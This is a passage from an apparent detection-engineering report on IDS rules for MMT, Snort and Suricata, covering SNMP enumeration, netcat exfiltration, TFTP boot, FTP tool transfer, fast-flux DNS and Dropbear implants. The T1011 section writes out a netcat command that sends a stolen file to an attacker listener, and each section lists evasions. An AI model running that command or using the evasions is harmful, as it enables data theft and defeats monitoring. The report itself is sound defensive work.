- CVE: none found — searched: fetch_intel.py T1018, the ATT&CK T1018 and T1046 pages, ET open emerging-scan.rules (a scan exploits no vulnerability)

### Rules 651, 652, 1093595, 1094591 and 1094592 — T1602.001 Data from Configuration Repository: SNMP (MIB Dump) (Metasploit snmp_enum over SNMPv1)

**Attack.** Metasploit's `auxiliary/scanner/snmp/snmp_enum` sends SNMPv1 requests with a known read community (default
`public`) to the agent on UDP 161. It reads the system group one object per GetRequest (sysName.0, then sysDescr.0,
sysContact.0...), then walks tables with GetNext requests that carry several columns at once: interfaces, addresses,
routes, TCP and UDP listeners, installed software. This dumps the device's configuration repository. The lab trace
(snmp-enum) is a source-cited reimplementation of the Metasploit 6.4.0 module's wire behaviour against a real net-snmp
5.9.4 agent, not the module itself.

**Signal.** SNMP, client to agent. MMT 651 and 652 read the SNMP_EXAMPLE plugin's typed fields (`pdu_type`,
`varbind_count`, `oid`). MMT 651: three single-varbind GetRequests from one source to one agent in the module's source
order sysName.0 (1.3.6.1.2.1.1.5.0), sysDescr.0 (1.3.6.1.2.1.1.1.0), sysContact.0 (1.3.6.1.2.1.1.4.0), within 5 s. MMT
652, Snort 1093595 and Suricata 1094591: the module's ifTable walk, a GetNextRequest carrying ifIndex, ifDescr,
ifPhysAddress and ifType (1.3.6.1.2.1.2.2.1.1, .2, .6, .3) in that order; MMT requires exactly 9 varbinds, the first
ifIndex. Suricata 1094592: 30 GetNext requests with community `public` from one source in 10 s. Distinctive because
pollers ask for several counters in one PDU, snmpwalk walks one column per request or uses GetBulk, and snmptable asks
columns in ascending order, while snmp_enum hard-codes index, descr, physaddress, type.

**Rule logic.** MMT 651: a THEN property with an inner THEN, each step 0+ to 5 s; events 2 and 3 tie `ip.src` and
`ip.dst` to event 1 (1 alert). MMT 652: a THEN with delay 0; event 1 requires `pdu_type == 1`, `varbind_count == 9` and
`em_snmp_ifindex(oid)`, an exact prefix match on ifIndex followed by end or a dot, so ifInOctets (.10) and ifOutOctets
(.16) do not match; one alert per GetNext step (4). Snort 1093595: `alert udp any any -> any 161`, `content:"|A1|"` then
the four OID prefixes, each with `distance 0` (4 alerts). Suricata 1094591: `alert snmp any any -> any 161`,
`snmp.pdu_type:1`, four chained contents (`distance:0; within:24`) and `threshold:type limit, track by_src, count 1,
seconds 60` (1 alert); 1094592: `snmp.pdu_type:1; snmp.community; content:"public"; bsize:6;` with
`detection_filter:track by_src, count 30, seconds 10` (92 alerts). Strength: signature for 651, 652, 1093595 and
1094591; threshold for 1094592. Constants: OIDs and column order from Metasploit 6.4.0 `snmp_enum.rb` (lines 51, 60, 64,
169-172), one GetNext per row from the Ruby SNMP `manager.rb` line 435 (Snort), community `public` from `snmp_client.rb`
line 28, PDU types from RFC 1157 and the OID BER prefix from RFC 1213; the 30-in-10-s count of 1094592 is lab-only and
MMT's 5 s step window is a design choice.

**Look-alikes.** NMS polling (snmp-nms) and the hard negative snmp-nms-public (SNMPv1, community `public`, two-varbind
GETs) gave 0 alerts on all five rules, as did every default scenario. An NMS whose discovery reads sysName.0,
sysDescr.0, sysContact.0 one per request would trip 651, and a manager that walks ifTable with these columns in this
order in one GetNext would trip 652, 1093595 and 1094591; the writers know of no common tool that does either, but did
not measure it. Any NMS walking a table with community `public` trips 1094592, once per walk. Only 1094592 reads the
community, so `public` access alone (ET 2101411) fires none of the others.

**Evasions.** GetBulk walks (SNMPv2c), single-column walks or another column order, a changed Get order or batched Gets
(651), SNMPv3 with privacy (no readable OIDs), walks of other tables only, and other modules (`snmp_login`, config copy
by SNMP SET) are missed. A non-default community or a walk slower than 30 GetNext per 10 s evades 1094592 only.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1602/001/ — MIB dump over SNMP
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/modules/auxiliary/scanner/snmp/snmp_enum.rb — system-group Gets in order (lines 51, 60, 64), nine-column ifTable walk (lines 169-172)
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/lib/msf/core/exploit/remote/snmp_client.rb — default community `public` and version 1 (lines 28-29)
- Detection: https://attack.mitre.org/techniques/T1602/001/ — DET0453, AN1249: abnormal queries for large sets of OIDs, repeated GETBULK/GETNEXT
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-snmp.rules — only GPL SNMP public access udp (sid 2101411), community "public" to UDP 161

**References.**
- ATT&CK: T1602.001 https://attack.mitre.org/techniques/T1602/001/ — Data from Configuration Repository: SNMP (MIB Dump)
- CAPEC: none found — searched: the ATT&CK T1602.001 page (Suricata writer)
- CVE: none found — searched: fetch_intel.py T1602.001, the ATT&CK page, ET open emerging-snmp.rules (snmp_enum uses a default community and exploits no CVE)

### Rules 656, 1093601, 1093600 and 1094593 — T1011 Exfiltration Over Other Network Medium (netcat raw upload to the HTTP-alternate port)

**Attack.** As captured, the attacker pipes a stolen plaintext file into netcat (`nc -N <server> 8080 < secret.txt`),
which streams the raw bytes, with no application framing, to the attacker's listener on a TCP port that firewalls
usually allow because it carries HTTP. The lab trace (nc-exfil) is real netcat-openbsd 1.226 traffic; MMT also used a
crafted trace holding an HTTP POST with continuation segments, a TLS record and a raw blob. ATT&CK's T1011 describes
another medium (Wi-Fi, cellular, Bluetooth); all three writers followed the capture's protocol column (TCP port 8080)
and wrote rules for what is on the wire, which is closer to T1048.

**Signal.** TCP, client to server port 8080: client data that is neither HTTP nor TLS. MMT 656: the first data segment
of a connection (16 bytes or more) opens neither with an HTTP method and a space, nor the HTTP/2 preface, nor a TLS
handshake record (`16 03`). Snort 1093600: a segment of 256 bytes or more that does not start with an HTTP method, on a
connection where helper 1093601 saw no request line. Suricata 1094593: a segment over 512 bytes holding no `HTTP/1.` and
not starting with `16 03`. Distinctive because the first client bytes on 8080 are normally a request line or a
ClientHello, while netcat sends the file's own bytes.

**Rule logic.** MMT 656: a THEN with delay 0; event 1 requires `tcp.dest_port == 8080`, `tcp.payload_len >= 16` and
`em_first_non_http()`, which records each flow in a fixed 4096-slot table and judges only its first payload, so POST
body continuations are ignored; event 2 adds the addresses. Snort helper 1093601 (`flowbits:noalert`, a helper with no
alert and no strength of its own) sets `srg.g4.http8080` on a client segment that starts with an HTTP or WebDAV method;
1093600: `alert tcp any any -> any 8080`, `flow:to_server,established`, `dsize:>=256`,
`flowbits:isnotset,srg.g4.http8080` and a negative-lookahead pcre on the methods. Suricata 1094593:
`flow:to_server,established; dsize:>512; content:!"HTTP/1."; content:!"|16 03|"; depth:2;` and `threshold:type limit,
track by_src, count 1, seconds 60`; flowbit helpers were tried and never took effect in Suricata 7.0.17 with this
replay, so the exclusion is per packet. Each rule gives 1 alert on nc-exfil; Snort and Suricata need checksum mode none
on these lab traces. Strength: heuristic for 656, 1093600 and 1094593 (the noalert helper 1093601 shares the file's heuristic line). Constants: port 8080 lab-only (named by the
capture metadata); HTTP methods from RFC 9110 section 9.1 (PATCH from RFC 5789; PROPFIND a lab-only Snort addition); `16
03` from RFC 8446; `HTTP/1.` from RFC 9112; the 256- and 512-byte floors are lab-only.

**Look-alikes.** Plain HTTP on 8080 (http-8080, three curl GETs) and every default scenario gave 0 in all engines; MMT's
crafted POST continuation and TLS connection gave 0 and only the blob alerted. Non-HTTP services on 8080 (management
consoles, agents, brokers) alert in all three. TLS on 8080 alerts Snort 1093600 (a ClientHello is over 256 bytes and
starts `16`) but not MMT 656 or Suricata 1094593. HTTP uploads to 8080 alert Suricata 1094593 on their continuation
segments, a case no trace exercised; Snort's silence on browser-sized requests relies on the helper and is untested on
8080.

**Evasions.** Another port, TLS (`ncat --ssl`; missed by MMT and Suricata, while Snort 1093600 alerts on a ClientHello),
a fake HTTP request line before the data, segments under the size floors, and, for MMT, a capture that starts
mid-connection are missed. Exfiltration over a real non-Ethernet medium, the ATT&CK sense of T1011, is invisible to all
three.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1011/ — exfiltration over a medium other than the C2 channel
- Attack: https://attack.mitre.org/techniques/T1048/ — exfiltration over an alternative, unencrypted non-C2 protocol
- Attack: https://man.openbsd.org/nc.1 — netcat writes stdin unframed to a TCP connection
- Attack: https://www.rfc-editor.org/rfc/rfc9110.txt — HTTP method tokens (section 9.1)
- Detection: none found — searched: ET open ruleset (https://rules.emergingthreats.net/open/suricata-7.0.3/emerging-all.rules, emerging-info.rules) for raw data on 8080, MITRE T1011 detection notes (DET0077 is host-side)

**References.**
- ATT&CK: T1011 https://attack.mitre.org/techniques/T1011/ — Exfiltration Over Other Network Medium; T1048 https://attack.mitre.org/techniques/T1048/ — Exfiltration Over Alternative Protocol; T1048.003 https://attack.mitre.org/techniques/T1048/003/ — Exfiltration Over Unencrypted Non-C2 Protocol
- CAPEC: none found — searched: the ATT&CK T1011 and T1048.003 pages (Suricata writer)
- CVE: none found — searched: fetch_intel.py T1011, the ATT&CK pages (no vulnerability involved)

### Rules 653, 1093605, 1094594 and 1094595 — T1542.005 Pre-OS Boot: TFTP Boot (network-device OS image fetched or written over TFTP)

**Attack.** An adversary who controls a network device's boot configuration points its netboot (`boot system
tftp://...`) at a TFTP server it controls. At reload the device reads a modified OS image (RRQ) and runs it, below the
running configuration; the capture's second mode writes an image to the server (WRQ). The lab traces (tftp-os-image,
tftp-os-upload) are real tftp-hpa 5.2 transfers; the "spoofed" server is simply attacker-controlled, and the SSH step
that changes the boot settings is not in the capture.

**Signal.** TFTP over UDP 69, client to server: a read or write request for a device OS image. MMT 653 reads the
TFTP_EXAMPLE plugin's `opcode`, `extension` and `mode` fields: opcode 1 or 2, extension `bin`, mode `octet`. Snort
1093605 matches the same on the raw request (file name ending `.bin`, mode `octet`). Suricata 1094595 (RRQ) and 1094594
(WRQ) match a file name of the Cisco IOS form `...-mz....bin`. Distinctive because config pulls, PXE loaders and phone
provisioning use netascii or other names (`startup-config.txt`, `pxelinux.0`, `*.efi`, `*.cfg`), while each match is an
OS image moving over unauthenticated TFTP.

**Rule logic.** MMT 653: a THEN with delay 0; event 1 requires `(opcode == 1 || opcode == 2)`, `extension == 'bin'` and
`mode == 'octet'`; event 2 adds the addresses; one alert per request. Snort 1093605: `alert udp any any -> any 69`,
`content:"|00|",depth 1`, `content:".bin|00|",nocase` (fast pattern),
`pcre:"/^\x00[\x01\x02][^\x00]{1,255}\.bin\x00octet\x00/i"`. Suricata 1094594/1094595: `alert udp any any -> any 69`
with the opcode at `depth:2`, `content:"-mz."; nocase; distance:0` and a pcre up to `.bin` and NUL, on the raw payload
because Suricata 7.0.17 has no TFTP file-name buffer. Each engine gives 1 alert per attack trace. Strength: policy for
653, 1093605, 1094594 and 1094595. Constants: opcodes and mode from RFC 1350 (lines 267 and 298, section 5); `bin` from
an omnisecu Cisco IOS naming guide (MMT, cited without a line number, a WARN), lab-only in Snort (cisco.com refused the
fetch); `-mz.` and `.bin` from Cisco's IOS reference guide (Suricata, fetched through TinyFish).

**Look-alikes.** tftp-config (a netascii config file) and all 12 default scenarios gave 0. Planned IOS upgrades and
image backups look exactly the same, which is why the rules are policy: each alert is a real image transfer. MMT and
Snort also fire on other `.bin` firmware (phones, access points, printers); Suricata's `-mz.` test limits it to Cisco
IOS names. Telling a rogue server apart needs an allow-list of TFTP servers, which none of the rules has.

**Evasions.** Another file name or suffix (`.img`, `.pkg`, no extension; for Suricata any non-Cisco naming), netascii
mode (MMT, Snort), image transfer over HTTP, FTP or SCP, and TFTP on a non-standard port are missed. DATA packets are
not read.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1542/005/ — TFTP boot of an unauthorised network-device OS image
- Attack: https://www.rfc-editor.org/rfc/rfc1350.txt — RRQ and WRQ opcodes, file name and mode layout
- Attack: https://www.omnisecu.com/cisco-certified-network-associate-ccna/naming-convention-of-cisco-ios-image-files.php — Cisco IOS image naming, `c2600-i-mz.122-28.bin`
- Attack: https://sec.cloudapps.cisco.com/security/center/resources/ios_nx_os_reference_guide — software image naming, `c2900-universalk9-mz.SPA.154-3.M3.bin`
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-tftp.rules — GPL TFTP Put (sid 2100518) and ET TFTP Outbound Read/Write Request (sids 2008120, 2008116) flag TFTP requests as policy events
- Detection: https://attack.mitre.org/techniques/T1542/005/ — DET0582, AN1603: boot configuration changes pointing to TFTP servers, unusual firmware loads

**References.**
- ATT&CK: T1542.005 https://attack.mitre.org/techniques/T1542/005/ — Pre-OS Boot: TFTP Boot
- CAPEC: none found — searched: the ATT&CK T1542.005 page (Suricata writer)
- CVE: none found — searched: fetch_intel.py T1542.005, the ATT&CK page, ET open emerging-tftp.rules (the technique abuses configuration, not a vulnerability)

### Rules 654, 655, 1093610, 1093611, 1094596 and 1094598 — T1105 Ingress Tool Transfer (Metasploit FTP server, RETR of an executable)

**Attack.** The attacker stages tools on Metasploit's `auxiliary/server/ftp` module. A compromised host logs in with any
user and password, lists the directory and downloads the tool (`RETR tool.exe`) on a passive data connection, bringing
it into the network. The lab trace (ftp-c2-download) pairs a source-cited reimplementation of the Metasploit 6.4.0 FTP
server with the real tnftp client; the executable is an inert MZ stub without a PE header.

**Signal.** FTP control channel. The signature part, server to client, is Metasploit's hard-coded reply text: MMT 654
reads reply 331 `User name okay, need password...` then 230 `Login OK` on the same connection; Snort 1093610 the 331
line with its three dots and CRLF; Suricata 1094596 the banner `220 FTP Server Ready` followed by that 331 line. RFC 959
ends this reply with one period and vsftpd says `Please specify the password.`, so the "..." is Metasploit's. The policy
part, client to server, is a `RETR` of an executable name: MMT 655 (RETR or STOR of .exe, .dll or .msi, from
`ftp.packet_request` and its parameter), Snort 1093611 (.exe/.dll/.scr/.msi/.ps1/.bat to port 21) and Suricata 1094598
(.exe).

**Rule logic.** MMT 654: a THEN with delay 0+ to 30 s; event 1 `ftp.packet_response_code == 331` with the exact text,
event 2 code 230 `Login OK` with the same addresses and port. MMT 655: a THEN with delay 0; RETR or STOR and
`em_ftp_exec_name()`, a bounded, case-folded suffix check that ignores trailing CR, LF or spaces. Snort 1093610:
`flow:to_client,established`, `content:"331 User name okay, need password...|0D 0A|",depth 40`; 1093611: `alert tcp any
any -> any 21`, `content:"RETR ",depth 5,nocase` and a suffix pcre. Suricata 1094596: `alert ftp`,
`flow:to_client,established`, both contents in one rule with `distance:0` (a flowbit helper on the banner never reached
the packet rule); 1094598: `content:"RETR "; startswith; content:".exe"; nocase; distance:0` plus a pcre. Each gives 1
alert on ftp-c2-download. Strength: signature for 654, 1093610 and 1094596; policy, class file-download-policy, for 655,
1093611 and 1094598. Constants: the reply texts from Metasploit 6.4.0 `ftp.rb` (lines 44, 54) and the FtpServer mixin
`ftp_server.rb` (lines 48, 87); RETR and STOR from RFC 959; .exe/.dll/.msi from nginx `mime.types` (MMT), .exe/.dll from
Microsoft's PE format page with .scr/.msi/.ps1/.bat lab-only (Snort), `.exe` from ET sid 2014906 (Suricata); MMT's 30 s
window is a design choice.

**Look-alikes.** vsftpd sessions (ftp-benign, ftp-lateral-*) gave 0 on the three signature rules; another server would
have to copy Metasploit's exact texts. The policy rules fire on every executable download over cleartext FTP (software
and driver mirrors), by design: Snort 1093611 and Suricata 1094598 each gave 1 alert on the T1570 ftp-lateral-download
trace (an .exe RETR from vsftpd, run as an extra), and MMT 655 is the same rule as for T1570. ftp-benign (`.txt` files)
gave 0, and http-exe-download, the base-rate scenario of the file-download-policy class run outside the gate, gave 0
because the rules read FTP only.

**Evasions.** Edited reply texts or another FTP server (signature rules), FTPS, renamed files (`tool.dat`) or archives,
`MGET` with wildcards or `APPE` (MMT), control channels on ports other than 21 (Snort 1093611), and HTTP, SMB or SCP
transfers are missed. Other modules built on the FtpServer mixin send the same texts and also match.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1105/ — ingress tool transfer, ftp named as a channel
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/modules/auxiliary/server/ftp.rb — 331 and 230 reply texts (lines 44, 54)
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/lib/msf/core/exploit/remote/ftp_server.rb — `220 FTP Server Ready` (line 48) and the 331 text (line 87)
- Attack: https://www.rfc-editor.org/rfc/rfc959.txt — RETR and STOR commands
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-info.rules — ET INFO .exe File requested over FTP (sid 2014906, line 1827)

**References.**
- ATT&CK: T1105 https://attack.mitre.org/techniques/T1105/ — Ingress Tool Transfer; T1570 https://attack.mitre.org/techniques/T1570/ — Lateral Tool Transfer
- CAPEC: none found — searched: the ATT&CK T1105 page (Suricata writer)
- CVE: none found — searched: fetch_intel.py T1105 and T1570, the ATT&CK pages (no vulnerability involved)

### Rules 655, 1093615, 1093616, 1094599 and 1094600 — T1570 Lateral Tool Transfer (executable copied between internal hosts over FTP)

**Attack.** From a compromised host the attacker logs in to another internal host's FTP server and uploads a tool (`STOR
lateral_tool.exe`) or pulls one (`RETR tool.exe`), so it can run on the next host; the file moves on a passive data
connection. The lab traces (ftp-lateral-upload, ftp-lateral-download) are real vsftpd 3.0.5 sessions; the executables
are inert MZ stubs without a PE header.

**Signal.** MMT 655 (shared with T1105), Snort 1093615 (STOR) and 1093616 (RETR) and Suricata 1094599 (STOR) read the
FTP control channel, client to server: an upload or download command whose file name ends in an executable suffix, seen
before the data channel opens. Suricata 1094600 reads the data instead: a TCP payload that starts with the DOS/PE magic
`MZ` between two unprivileged ports (passive data) or from port 20 (active data), in either direction. Clear-text FTP
transfer of Windows executables between hosts is rare in normal file sharing.

**Rule logic.** MMT 655: as in the T1105 subsection, a RETR or STOR with a .exe, .dll or .msi name (1 alert on each
lateral trace). Snort 1093615/1093616: `alert tcp any any -> any 21`, `flow:to_server,established`, `content:"STOR "` or
`content:"RETR "` with `depth 5,nocase`, then a pcre on .exe/.dll/.scr/.msi/.ps1/.bat. Suricata 1094599: `alert ftp`,
`flow:to_server,established; content:"STOR "; startswith; content:".exe"; nocase; distance:0` plus a pcre; 1094600:
`alert tcp any [20,1024:] -> any [1024:]`, `flow:established; content:"MZ"; depth:2;` and a threshold limit of 1 per
source per 60 s. An `ftp-data` `file.data` rule and an xbits link from the control channel gave 0 alerts: Suricata did
not link the passive data connections in these traces. Strength: policy, class file-download-policy, for 655, 1093615,
1093616 and 1094599; heuristic, class file-download-policy, for 1094600. Constants: STOR, RETR, port 20 and PASV from
RFC 959; suffixes from nginx `mime.types` (MMT), the Microsoft PE format page with .scr/.msi/.ps1/.bat lab-only (Snort),
ET sid 2014906 (Suricata); `MZ` from the Wikipedia DOS MZ executable page.

**Look-alikes.** ftp-benign (`.txt` reports) and the default scenarios gave 0. Software distribution over FTP fires the
policy rules by design; the executable RETR in the T1105 trace fired Snort 1093616 and Suricata 1094600 (1 each, as
extras). 1094600 can also fire on any high-port flow whose segment starts with `MZ` by chance (P2P, backup, a reassembly
boundary); http-exe-download (extra, HTTP on port 80) gave 0.

**Evasions.** Renamed files or archives, packing or encrypting the tool (1094600), FTPS, SMB, SCP or HTTP transfers,
control channels off port 21 (Snort), and an active data connection from a server port below 1024 other than 20
(1094600) are missed. MMT and Snort do not read the data connection's MZ bytes.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1570/ — lateral tool transfer; its detection strategy (DET0183, AN0517) names ftp transfers to internal systems
- Attack: https://www.rfc-editor.org/rfc/rfc959.txt — STOR and RETR, port 20 and PASV
- Attack: https://en.wikipedia.org/wiki/DOS_MZ_executable — the DOS/PE header begins with "MZ"
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-info.rules — ET INFO .exe File requested over FTP (sid 2014906, line 1827)

**References.**
- ATT&CK: T1105 https://attack.mitre.org/techniques/T1105/ — Ingress Tool Transfer; T1570 https://attack.mitre.org/techniques/T1570/ — Lateral Tool Transfer
- CAPEC: none found — searched: the ATT&CK T1570 page (Suricata writer)
- CVE: none found — searched: fetch_intel.py T1105 and T1570, the ATT&CK pages (no vulnerability involved)

### Rules 658, 1093620 and 1094601 — T1568.001 Dynamic Resolution: Fast Flux DNS (BIND zone rotating short-TTL A records)

**Attack.** The C2 domain resolves to many compromised hosts. Its authoritative server answers with several A records at
a short TTL, and the operator replaces the set every few minutes, so clients reach C2 through a changing pool of proxies
and blocking one address fails. The lab trace (dns-fastflux) is real BIND 9.18.39 and dig traffic from a zone that
answers 5 A records at TTL 30 and rotates them.

**Signal.** DNS responses, server to client. MMT 658 reads the dns_answers extension (`dns.qname`, `dns.a_count`,
`dns.a_ttl_max`, `dns.a_addresses`): two answers for the same name within 600 s, each with 4 or more A records whose
largest TTL is 180 s or less, the later sharing no address with the earlier. Snort 1093620: one response with ANCOUNT 5
or more whose first answer is an A/IN record owned by the query name (`C0 0C`, no CNAME) with TTL 600 s or less.
Suricata 1094601: ANCOUNT 4 or more, the first four answers consecutive A/IN records on the query name, the first with
TTL 300 s or less. Only MMT checks rotation: ICANN SAC025 describes the whole set replaced at TTL expiry, and that CDNs
keep part of their pool is a design assumption taken from the dns-cdn scenario, not a fetched source. Snort and Suricata
see one response at a time.

**Rule logic.** MMT 658: a THEN with delay 0+ to 600 s; event 1 requires `dns.qr == 1`, `dns.a_count >= 4` and
`dns.a_ttl_max <= 180`; event 2 the same shape with `dns.qname == dns.qname.1` and `em_658_disjoint()`, which compares
both address lists; 13 alerts on 15 answers. Snort 1093620: `alert udp any 53 -> any any`, `byte_test` for the QR bit
and ANCOUNT >= 5, `content:"|C0 0C 00 01 00 01|",offset 12` and `byte_test:4,<=,600,0,relative` (15 alerts). Suricata
1094601: `byte_test:1,&,0x80,2; byte_test:2,>=,4,6;`, the first A/IN content with TTL <= 300, then three more at a
16-byte stride, on the raw payload because Suricata 7.0.17 has no DNS answer or TTL buffer (15 alerts). Strength:
heuristic, class dns-heuristic, for 658, 1093620 and 1094601. Constants: MMT's TTL 180, 4 records and whole-set
replacement from SAC025, its 600 s window lab-only; Snort's TTL 600 from Wikipedia's fast flux page, ANCOUNT 5 lab-only;
Suricata's TTL 300 from CISA AA25-093A (addresses change every 3 to 5 minutes) and 4 records from SAC025; header offsets
from RFC 1035.

**Look-alikes.** The dns-cdn look-alike (8 A records, TTL 60, half rotated) gave 6 alerts on Snort 1093620 and on
Suricata 1094601, so both writers moved it to extras without retuning and their runs are PARTIAL. MMT 658 gave 0 because
the sets overlap, but its writer read the dns-cdn description before designing, so that result is not independent
evidence. dns-benign (TTL 3600/86400) and the dns scenario gave 0 everywhere. On a busy resolver the Snort and Suricata
rules match many CDN and round-robin answers (Suricata's estimate: hundreds to thousands a day); MMT matches load
balancers that hand out an entirely new set of 4 or more addresses.

**Evasions.** Fewer records per answer, TTLs above each bound, answers through a CNAME (Snort, Suricata), partial
rotation (MMT), NS-only double flux, DNS over TCP, DoH or DoT, and a sensor that only sees answers a resolver serves
from cache are missed.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1568/001/ — fast flux: many addresses per name, short TTLs, round robin
- Attack: https://www.icann.org/en/system/files/files/sac-025-en.pdf — ICANN SSAC SAC025: A-record set replaced at TTL expiry, four A records at TTL 180
- Detection: https://www.cisa.gov/news-events/cybersecurity-advisories/aa25-093a — analyse TTL values, IP diversity and rotation
- Detection: https://unit42.paloaltonetworks.com/fast-flux-101/ — small TTL and frequently updated records
- Detection: https://en.wikipedia.org/wiki/Fast_flux — single-flux TTLs of 180-600 s

**References.**
- ATT&CK: T1568.001 https://attack.mitre.org/techniques/T1568/001/ — Dynamic Resolution: Fast Flux DNS
- CAPEC: none found — searched: the ATT&CK T1568.001 page (Suricata writer)
- CVE: none found — searched: fetch_intel.py T1568.001, the ATT&CK page, ET open emerging-dns.rules (fast flux exploits no vulnerability)

### No rule (T1001.002-Data_Obfuscation-SSH) — T1001.002 Data Obfuscation (steghide JPEG copied with scp over SSH)

**Attack.** The attacker hides data in a JPEG with steghide and copies the image with scp, so the transfer looks like an
ordinary picture copy. The lab trace (scp-stego-jpg) is a real OpenSSH 9.6p1 session; its benign twin is scp-benign.

**Signal.** None usable. The image travels inside SSH, encrypted after key exchange. The banners, KEXINIT and HASSH are
the same as in the benign SSH traces, and scp-stego-jpg and scp-benign differ by under 0.2 kB, so neither the image nor
its size marks the steganography.

**Rule logic.** No rule was written in any engine; there is no rule file for this capture. All three writers rejected an
"any SSH session" rule: it would be presence-only and would fire on the capture's own benign traces (ssh-benign,
scp-benign). MMT has a further gap: mmt-dpi exposes no `ssh` field, and its writer drafted (did not file) a DPI request
for the identification strings and KEXINIT lists. Host or peer novelty would need a learned baseline, which none of the
engines can build from one trace.

**Look-alikes.** Every scp copy of an image looks exactly like the attack, which is why no rule exists. The Dropbear
rules 657, 1093625 and 1094602 gave 0 on this trace (OpenSSH server).

**Evasions.** Nothing to evade on the wire: the evidence is the file content, visible only on the endpoints.

**Sources.**
- Attack: https://www.rfc-editor.org/rfc/rfc4253.txt — SSH transport layer: after the key exchange everything the session carries is encrypted
- Detection: none found — searched: rulegen/mmt-G4.md, rulegen/snort-G4.md, rulegen/suricata-G4.md (encrypted content, no network signal)

**References.**
- ATT&CK: T1001.002 https://attack.mitre.org/techniques/T1001/002/ — Data Obfuscation: Steganography (name and URL from the lab notes in lab/shared/G4)
- CAPEC: none found — searched: the three writer reports' no-rule notes
- CVE: none found — searched: the three writer reports (steganography over SSH exploits no vulnerability)

### No rule (T1021.004-Remote_Services-SSH) — T1021.004 Remote Services (interactive OpenSSH login with valid credentials)

**Attack.** The attacker logs in to a remote host over SSH with valid credentials and runs commands there, as an
administrator would. The lab trace (ssh-session) is a real OpenSSH 9.6p1 session.

**Signal.** None usable. The banners, KEXINIT and the encrypted session look like the ssh-benign admin session: same
OpenSSH 9.6p1 identification strings, same algorithm lists and HASSH, and similar sizes. The commands are encrypted
after key exchange.

**Rule logic.** No rule was written in any engine; there is no rule file for this capture. The only signal left is "an
SSH session exists", a presence-only rule that would fire on all benign SSH and on this capture's own benign trace. A
new client-server pair could mark lateral movement, but that needs a baseline over the deployment, not a single-capture
rule (Snort and Suricata writers: feasibility.md, Known limits). mmt-dpi also exposes no `ssh` field.

**Look-alikes.** Every legitimate admin SSH login looks exactly like the attack, which is why no rule exists. The
Dropbear rules 657, 1093625 and 1094602 gave 0 on this trace.

**Evasions.** Nothing to evade on the wire: logins with stolen credentials show only in host logs (auth events, source
address, time) or a learned baseline of SSH peers.

**Sources.**
- Attack: https://www.rfc-editor.org/rfc/rfc4253.txt — SSH transport layer: identification strings and key exchange in clear, the rest encrypted
- Detection: none found — searched: rulegen/mmt-G4.md, rulegen/snort-G4.md, rulegen/suricata-G4.md (no network signal beyond the presence of SSH)

**References.**
- ATT&CK: T1021.004 https://attack.mitre.org/techniques/T1021/004/ — Remote Services: SSH (name and URL from the lab notes in lab/shared/G4)
- CAPEC: none found — searched: the three writer reports' no-rule notes
- CVE: none found — searched: the three writer reports (a login with valid credentials exploits no vulnerability)

### Rules 657, 1093625 and 1094602 — T1200 Hardware Additions (added device running the Dropbear SSH server)

**Attack.** The attacker plugs a small device into the network, an implant board or a USB-attached computer running its
own SSH server, and logs in to it remotely to use it as a foothold. The lab trace (ssh-hw-addition) is real traffic: the
added device runs Dropbear 2022.83 and the attacker connects with OpenSSH. That the device runs Dropbear is the lab's
modelling choice; the capture metadata does not name the SSH server.

**Signal.** TCP, server to client: the SSH identification string `SSH-2.0-dropbear` at the start of the server's first
segment (Dropbear's `LOCAL_IDENT`, RFC 4253 section 4.2). MMT 657 reads it from `tcp.p_payload` on server port 22: a
WORKAROUND, because mmt-dpi exposes no `ssh` field and leaves this session `tcp.unknown`. Snort 1093625 reads the first
server segment on any port; Suricata 1094602 reads the `ssh.software` buffer. Distinctive because servers and
workstations normally announce OpenSSH, while Dropbear is the SSH server of embedded and implant-class devices; it marks
an embedded device answering, not that the device was added.

**Rule logic.** MMT 657: a THEN with delay 0; event 1 requires `tcp.src_port == 22`, `tcp.payload_len >= 16` and
`em_dropbear_banner()`, a bounded 16-byte `memcmp` at offset 0; event 2 adds the addresses. Snort 1093625: `alert tcp
any any -> any any`, `flow:to_client,established`, `content:"SSH-2.0-dropbear",depth 16`. Suricata 1094602: `alert ssh
any any -> any any`, `flow:to_client,established; ssh.software; content:"dropbear"; nocase; startswith;` and
`threshold:type limit, track by_src, count 1, seconds 3600`. Each gives 1 alert on ssh-hw-addition; Snort and Suricata
need checksum mode none on this trace. Strength: presence-only for 657, 1093625 and 1094602. Constants:
`SSH-2.0-dropbear_` from Dropbear 2022.83 `sysoptions.h` line 10, the identification-string layout from RFC 4253 (line
214, section 4.2).

**Look-alikes.** OpenSSH servers (ssh-benign, scp-benign and the four OpenSSH attack captures) and the default scenarios
gave 0 in all engines. Every legitimate Dropbear device (OpenWrt and home routers, NAS boxes, IoT gateways, cameras,
BMCs, some switches) alerts: one alert per session in MMT and Snort, one per server per hour in Suricata. The rules
cannot tell an implant from managed embedded gear and are useful only against an inventory of expected embedded SSH
servers.

**Evasions.** An implant running OpenSSH (a Raspberry Pi with its stock OS), a patched banner, an implant that calls out
through a reverse tunnel so no server banner crosses the network, or another protocol are missed. SSH on a port other
than 22 evades MMT 657 only; Snort is port-agnostic and Suricata uses protocol detection.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1200/ — hardware additions: devices introduced into a network for access
- Attack: https://raw.githubusercontent.com/mkj/dropbear/DROPBEAR_2022.83/sysoptions.h — line 10, `LOCAL_IDENT "SSH-2.0-dropbear_" DROPBEAR_VERSION`
- Attack: https://www.rfc-editor.org/rfc/rfc4253.txt — section 4.2, identification string `SSH-protoversion-softwareversion`
- Detection: https://attack.mitre.org/techniques/T1200/ — DET0069, detect unauthorized hardware additions; mitigation: restrict DHCP to registered devices (no Dropbear banner rule found in ET open)

**References.**
